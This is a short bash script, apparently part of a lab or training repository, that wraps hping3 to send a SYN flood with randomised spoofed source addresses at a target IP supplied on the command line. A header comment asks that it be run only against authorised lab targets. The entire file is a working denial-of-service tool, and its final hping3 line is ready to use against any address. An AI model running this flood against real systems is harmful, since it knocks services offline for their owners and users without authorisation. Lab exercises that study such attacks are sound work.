#!/bin/bash
##################################################
# attack-ddos-synflood.sh
# Reference wrapper for Attack 1 (DDoS / SYN flood) from docs/attack-01-ddos-synflood.md
# Usage: ./attack-ddos-synflood.sh <target-ip>
# Run only against a lab target you own or are authorized to test.
##################################################

if [ $# -ne 1 ]; then
    echo "Usage: $0 <target-ip>"
    exit 1
fi

TARGET="$1"

echo "Starting SYN flood against ${TARGET}. Press Ctrl+C to stop."
hping3 -S --flood --rand-source "$TARGET" -p ++1
